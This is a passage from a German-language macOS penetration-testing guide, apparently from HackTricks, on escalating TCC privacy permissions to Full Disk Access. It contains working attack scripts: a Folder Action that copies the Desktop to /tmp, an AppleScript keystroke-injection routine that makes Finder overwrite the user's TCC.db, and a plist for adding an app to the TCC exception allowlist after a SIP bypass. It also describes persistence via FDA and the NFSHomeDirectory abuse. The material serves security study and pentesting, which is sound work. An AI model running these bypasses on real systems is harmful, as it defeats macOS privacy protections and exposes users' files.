app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automatisierung (SE) + Bedienungshilfen für FDA

Automatisierung für **`System Events`** + Bedienungshilfen (mit `kTCCServicePostEvent` und `kTCCServiceAccessibility`) ermöglicht das Senden von **Tastatureingaben an Prozesse**. So können Sie den Finder missbrauchen, um die TCC.db des Benutzers zu ändern oder einer beliebigen App FDA zu gewähren (dabei wird möglicherweise nach einem Passwort gefragt).

Beispiel: Finder überschreibt die TCC.db des Benutzers:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` für FDA\*

Auf dieser Seite finden Sie einige [**Payloads zum Ausnutzen der Bedienungshilfen-Berechtigungen**](macos-tcc-payloads.md#accessibility), um Ihre Berechtigungen bis hin zu FDA auszuweiten\* oder beispielsweise einen Keylogger auszuführen.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client für FDA**

Wenn Sie über **`kTCCServiceEndpointSecurityClient`** verfügen, haben Sie FDA. Ende.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File für FDA

**`kTCCServiceSystemPolicySysAdminFiles`** ermöglicht es, das Attribut **`NFSHomeDirectory`** eines Benutzers zu **ändern** , wodurch dessen Benutzerordner geändert wird und somit ermöglicht, **TCC zu umgehen**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Benutzer-TCC-Datenbank für FDA

Mit **Schreibberechtigungen** für die **TCC-Datenbank des Benutzers** können Sie sich selbst **keine** **`FDA`** -Berechtigungen erteilen. Das kann nur über die in der Systemdatenbank gespeicherte Berechtigung erfolgen.

Sie **können** sich jedoch selbst **`Automation rights to Finder`** erteilen und die vorherige Technik missbrauchen, um Ihre Berechtigungen bis hin zu FDA auszuweiten\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA für TCC-Berechtigungen**

Der TCC-Name für **Vollzugriff auf die Festplatte** lautet **`kTCCServiceSystemPolicyAllFiles`**.

Ich glaube nicht, dass dies eine echte Rechteausweitung ist, aber vielleicht ist es dennoch nützlich: Wenn Sie ein Programm mit FDA kontrollieren, können Sie **die TCC-Datenbank des Benutzers ändern und sich selbst beliebige Zugriffsrechte erteilen**. Dies kann als Persistenztechnik nützlich sein, falls Sie Ihre FDA-Berechtigungen verlieren.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**SIP-Umgehung zur Umgehung von TCC**

Die systemweite **TCC-Datenbank** wird durch **SIP** geschützt. Deshalb können nur Prozesse mit den **angegebenen Berechtigungen sie ändern** . Wenn ein Angreifer also einen **SIP-Bypass** über eine **Datei** findet (also eine durch SIP geschützte Datei ändern kann), kann er Folgendes tun:

- Den Schutz einer TCC-Datenbank **entfernen** und sich selbst alle TCC-Berechtigungen erteilen. Beispielsweise könnte er eine dieser Dateien missbrauchen:
  - Die TCC-Systemdatenbank
  - REG.db
  - MDMOverrides.plist

Es gibt jedoch noch eine weitere Möglichkeit, diesen **SIP-Bypass zu nutzen, um TCC zu umgehen**: Die Datei `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` ist eine Zulassungsliste von Apps, die eine TCC-Ausnahme benötigen. Wenn ein Angreifer also den **SIP-Schutz** dieser Datei **entfernen und seine eigene App** hinzufügen kann, kann diese App TCC umgehen.\
Zum Beispiel, um Terminal hinzuzufügen:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>TCC-Bypässe


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Ein genauer Blick auf macOS TCC.db – Rainforest-QA-Blog](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command – Skript zum Verfolgen von com.apple.macl (Gist von brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [com.apple.macl verfolgen und analysieren](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [macOS-Datenschutz durch TCC umgehen – versehentlich und absichtlich](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Home-Verzeichnis ändern und TCC umgehen, auch bekannt als CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL-Injection in TCC: und warum sie (wahrscheinlich) kein Sicherheitsrisiko war (diesmal)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Speicherort und Beschaffung von TCC.db unter macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Die macOS-App-Sandbox konfigurieren](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Kameraberechtigung](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Einstellungen der Payload „Steuerung der Datenschutzrichtlinien“ für die Geräteverwaltung von Apple-Geräten](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Eine macOS-Intrusion untersuchen: von der Köderung bis zur Kompromittierung](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
